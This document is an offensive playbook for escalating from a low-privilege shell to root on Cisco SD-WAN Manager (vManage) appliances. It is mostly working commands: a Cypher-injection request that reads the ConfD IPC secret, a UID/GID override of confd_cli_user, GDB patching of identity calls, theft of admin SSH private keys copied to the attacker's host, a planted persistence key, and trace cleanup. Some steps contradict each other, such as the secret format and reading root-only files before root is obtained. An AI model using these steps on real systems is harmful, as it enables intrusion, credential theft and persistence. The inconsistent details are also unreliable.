# Cisco SD-WAN Manager (vManage) — Local Privilege Escalation Field Playbook

Target platform: Cisco Catalyst SD-WAN Manager / vManage (19.2.x and similar releases).
Assume a shell on the appliance as `vmanage`, `netadmin`, or `vmanage-admin`.

| Path | Technique | Requires | Result |
|---|---|---|---|
| 1 | ConfD IPC secret disclosure + `confd_cli_user` | `vmanage` shell, readable `/etc/confd/confd_ipc_secret`, root-readable copy of `/usr/bin/confd_cli_user` | root shell |
| 2 | GDB identity patching of `confd_cli` | `vmanage` shell, GDB, `confd_cli` reads caller UID/GID at runtime | root shell |
| 3 | Multitenancy upload/import handlers | `vmanage-admin`, writable upload dir, privileged import worker | file write as root / RCE |
| 4 | vManage-admin SSH material theft | `vmanage-admin` shell, readable `~/.ssh` | pivot to another host or reused creds |

## Preconditions

- Valid low-privilege shell on the vManage appliance as one of: `vmanage`, `netadmin`, `vmanage-admin`.
- SSH access to the controller (port 22). Web/API access is not required for Paths 1–2.
- For Path 1: `/etc/confd/confd_ipc_secret` readable by your user, and a copy of `/usr/bin/confd_cli_user` obtainable from the rootfs.
- For Path 2: `gdb` installed on the appliance, or a static copy of `confd_cli` you can run locally.
- For Paths 3–4: `vmanage-admin` privileges (tenant upload features are admin-gated in the reported builds).
- If you have no foothold yet, attack the control-plane services first (notably 12346/udp) and come back here.

## Quick local triage

**When to use:** immediately after obtaining a low-privilege shell, to decide which path is live.

1. Enumerate the ConfD/DB/CLI processes and listening sockets:

```
ps auxww | egrep 'confd|cmdptywrapper|neo4j|vdaemon'
ss -lntp | egrep '4565|830|8443'
```

2. Look for ConfD IPC and control sockets:

```
find /run /var/run -maxdepth 2 -type s 2>/dev/null | egrep 'confd|cli|rest|mgmt'
```

3. Check readability of the IPC secret and the CLI binaries:

```
ls -l /etc/confd/confd_ipc_secret /usr/bin/confd_cli /usr/bin/confd_cli_user
```

4. Check for admin SSH material and tenant-upload handlers:

```
ls -la /home/vmanage-admin/.ssh 2>/dev/null
grep -R "tenant-upload\|tenant-list" /opt /usr 2>/dev/null | head
```

5. Branch on the results:

| Observation | Path |
|---|---|
| `confd_ipc_secret` readable by current user | Path 1 immediately practical |
| `confd_cli_user` present but root-only | Path 1 needs rootfs extraction; try Path 2 |
| `confd_ipc_secret` readable but no `confd_cli_user` copy | Path 1 (read secret) + Path 2 |
| `~/.ssh` of `vmanage-admin` populated | Path 4 |
| `tenant-upload` handlers found | Path 3 |

## Path 1 — ConfD IPC secret + `confd_cli_user`

**When to use:** `/etc/confd/confd_ipc_secret` is readable by your current user.

1. Confirm ownership and permissions on the secret:

```
vmanage:~$ ls -al /etc/confd/confd_ipc_secret

-rw-r----- 1 vmanage vmanage 42 Mar 12 15:47 /etc/confd/confd_ipc_secret
```

2. Obtain the secret value. If Neo4j runs with `vmanage` privileges, the Cypher injection in the device-group API can read the file directly. Replay the request:

```
GET /dataservice/group/devices?groupId=test\\\'<>\"test\\\\")+RETURN+n+UNION+LOAD+CSV+FROM+\"file:///etc/confd/confd_ipc_secret\"+AS+n+RETURN+n+//+' HTTP/1.1

Host: vmanage-XXXXXX.viptela.net

[...]

"data":[{"n":["3708798204-3215954596-439621029-1529380576"]}]}
```

   The returned value is the IPC secret (a 32-digit numeric string in the reported builds).

3. Stage the secret in a file with no trailing newline:

```
vManage:~$ echo -n "3708798204-3215954596-439621029-1529380576" > /tmp/ipc_secret
```

4. Point the CLI at your copy of the secret:

```
vManage:~$ export CONFD_IPC_ACCESS_FILE=/tmp/ipc_secret
```

5. Get a copy of `/usr/bin/confd_cli_user`. It is root-readable in the reported setups, so extract it from the appliance rootfs (copy `/usr/bin/confd_cli_user` plus its shared libraries to a writable directory), or pull it from a container/overlay layer where it is not permission-restricted. Keep the binary executable (`chmod 0755`).

   Note: `confd_cli` takes no command-line arguments — it always invokes `/usr/bin/confd_cli_user`, which is why the helper must be obtained separately.

6. Run the helper with UID/GID override to drop into a root Viptela CLI:

```
vManage:~$ /tmp/confd_cli_user -U 0 -G 0

Welcome to Viptela CLI

admin connected from 127.0.0.1 using console on vManage

vManage# vshell

vManage:~# id

uid=0(root) gid=0(root) groups=0(root)
```

7. Escalate from the Viptela CLI into a normal root shell. `vshell` provides a shell; verify with `id`. If `vshell` is restricted, look for command execution primitives inside the CLI (`configure` mode, `send`/`ping`-style ops, `bash`-equivalent commands) that run as root.

## Path 2 — GDB identity patching of `confd_cli`

**When to use:** you cannot read `/usr/bin/confd_cli_user` (root-only) but you can read/execute `confd_cli`, and GDB is available. `confd_cli` collects the caller's UID and GID at runtime and passes them down to the helper; forcing those to 0 makes the helper execute as root.

1. Confirm the identity check exists. Disassemble `confd_cli` and look for the UID/GID collection calls:

```
gdb /usr/bin/confd_cli
(gdb) info functions | egrep 'getuid|getgid|getegid|geteuid'
```

   If the binary is stripped, use `objdump -d /usr/bin/confd_cli | egrep -n 'getuid|getgid'` or `strings /usr/bin/confd_cli | egrep -i 'uid|gid'`.

2. Prepare a writable working copy so you do not corrupt the on-disk binary:

```
cp /usr/bin/confd_cli /tmp/confd_cli
chmod 0755 /tmp/confd_cli
```

3. Patch the identity returns under GDB. Generic skeleton — adjust the symbol names to what step 1 found:

```
gdb --args /tmp/confd_cli
(gdb) break getuid
(gdb) run
(gdb) return (unsigned int)0
(gdb) break getgid
(gdb) continue
(gdb) return (unsigned int)0
(gdb) continue
```

4. Alternative if symbols are absent: break on the PLT stubs, or patch the return value in the register right after the call:

```
(gdb) break *0x<address-of-getuid-plt>
(gdb) run
(gdb) set $rax = 0
(gdb) continue
```

5. Once UID/GID are forced to 0, the ConfD IPC secret becomes usable. Take the secret (readable as root via `cat /etc/confd/confd_ipc_secret`), stage it, and continue with Path 1 steps 3–7 using the on-disk helper:

```
cat /etc/confd/confd_ipc_secret > /tmp/ipc_secret
export CONFD_IPC_ACCESS_FILE=/tmp/ipc_secret
/usr/bin/confd_cli_user -U 0 -G 0
```

**Cautions:**

- Hardened builds may not call libc `getuid`/`getgid` (direct syscalls, or `getresuid`); check for `getresuid`/`getresgid` and patch all three fields.
- If the binary is setuid/setgid or the GDB ptrace is blocked by `yama`/`ptrace_scope`, run GDB as the same user as the target and avoid sudo (sudo changes the traced UID).
- Patching in memory only affects the live process; persist by replacing the on-disk copy in the writable path and keeping `CONFD_IPC_ACCESS_FILE` pointed at your secret copy.

## Path 3 — Multitenancy upload / import handlers

**When to use:** you hold `vmanage-admin` and the appliance exposes tenant upload/import functionality.

1. Enumerate the handler code and endpoints:

```
grep -R "tenant-upload\|tenant-list" /opt /usr 2>/dev/null | head
```

2. Identify the privileged worker the upload path hands off to. In the reported research the import/upload pipeline runs with elevated privileges and writes into root-owned directories.

3. Locate the upload staging directory and check whether it is writable, world-readable, or a symlink target you can pre-place:

```
ls -la /var/lib/vmanage /opt/cisco-* /tmp/tenant* 2>/dev/null
```

4. Check whether the handler preserves the uploaded filename and extension, and whether any code path executes the file (for example a plugin, script, or archive unpacked into a searched path).

5. Upload a benign probe first to confirm the write location and the runtime identity of the handler (a file that reveals `id` output on execution, or a reverse shell one-liner dropped into a directory the worker executes from).

6. Confirm the effect:

```
id
ls -l <uploaded-file>
```

## Path 4 — vManage-admin SSH material

**When to use:** you have a `vmanage-admin` shell and the admin account's SSH directory is readable.

1. List the SSH directory:

```
ls -la /home/vmanage-admin/.ssh 2>/dev/null
```

2. Inspect contents and permissions:

```
ls -la /home/vmanage-admin/.ssh/*
cat /home/vmanage-admin/.ssh/authorized_keys 2>/dev/null
```

3. Take the private keys if present and move them to your own host; attempt reuse against adjacent controllers, jump hosts, and the orchestrator network:

```
scp vmanage-admin@<vmanage-host>:/home/vmanage-admin/.ssh/id_rsa /tmp/
```

4. Enumerate which hosts accept that key. Test against every in-scope management address discovered during triage.

5. Plant a persistence key if authorized access is needed later:

```
echo 'ssh-ed25519 AAAA...' >> /home/vmanage-admin/.ssh/authorized_keys
chmod 600 /home/vmanage-admin/.ssh/authorized_keys
```

## Local-only API surface

**When to use:** the appliance exposes localhost REST endpoints that may accept the ConfD or admin session context without credentials.

1. Enumerate local listeners after gaining root or a privileged CLI:

```
ss -lntp | egrep '4565|830|8443'
```

2. Probe the admin/ConfD APIs over loopback with the session established by `confd_cli_user` (cookie or token from the CLI session):

```
curl -sk -H 'Cookie: <session>' https://127.0.0.1:8443/dataservice/...
```

3. Prioritize endpoints that read or write files on disk (import, template, diagnostic-package upload) — those combine with Path 3.

## Post-escalation validation

1. Confirm identity and host:

```
id
hostname
uname -a
```

2. Record the persistence mechanism you used (in-memory GDB patch, replaced `confd_cli_user` copy, planted SSH key).

3. Clean up before pivoting:

```
rm -f /tmp/ipc_secret /tmp/confd_cli
```

4. Establish an authorized, durable shell for the operator:

```
python3 -c 'import pty,os,sys; os.execvp("/bin/sh",["sh"])'
```

## Notable caveats

| Item | Detail |
|---|---|
| IPC secret format | 32-digit numeric string in reported builds; write it with `echo -n` to avoid a trailing newline corrupting the value |
| Helper binary | `confd_cli` ignores argv; `/usr/bin/confd_cli_user` must be run directly and is root-readable (mode not world-readable) in reported setups |
| Neo4j privileges | Runs as `vmanage` in the reported configuration, which is what makes the file-read primitive available to a low-privilege user |
| Secret file perms | `-rw-r----- vmanage vmanage` — readable only by `vmanage` and root |
| GDB availability | Not present on all builds; if absent, copy the binary to a local Linux host with matching architecture and patch there |
